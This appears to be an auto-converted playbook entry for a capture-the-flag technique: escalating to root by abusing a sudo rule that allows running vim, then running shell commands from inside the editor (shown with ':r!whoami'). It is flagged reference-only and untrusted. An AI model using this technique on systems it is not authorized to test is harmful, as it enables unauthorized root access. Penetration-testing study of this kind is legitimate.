---
id: challenge-sudo-vim-privilege-escalation-072992
name: sudo vim privilege escalation
description: If we can execute "vim" command as root, we can execute the shell command in the vim editor.
category: pwn
triggers: [sudo vim privilege escalation, general, unknown, sudo, vim, privilege, escalation]
tools: [python, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-0582a1e6f773
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo vim privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-0582a1e6f773.json` (`TECH-221A5F7A49AC0AE1`)
**Source validation:** `imported`

## When to use

- sudo vim privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute "vim" command as root, we can execute the shell command in the vim editor.

```bash
sudo -l

(ALL) NOPASSWD: vim example.txt
```

### 2. Exploitation

Simply run "vim" command as root. In Vim editor, we can run shell commands as root.

```bash
sudo vim example.txt
```

### 3. Exploitation (command 2)

Simply run "vim" command as root. In Vim editor, we can run shell commands as root.

```bash
:r!whoami
```

## Placeholders to review

`ALL`, `NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
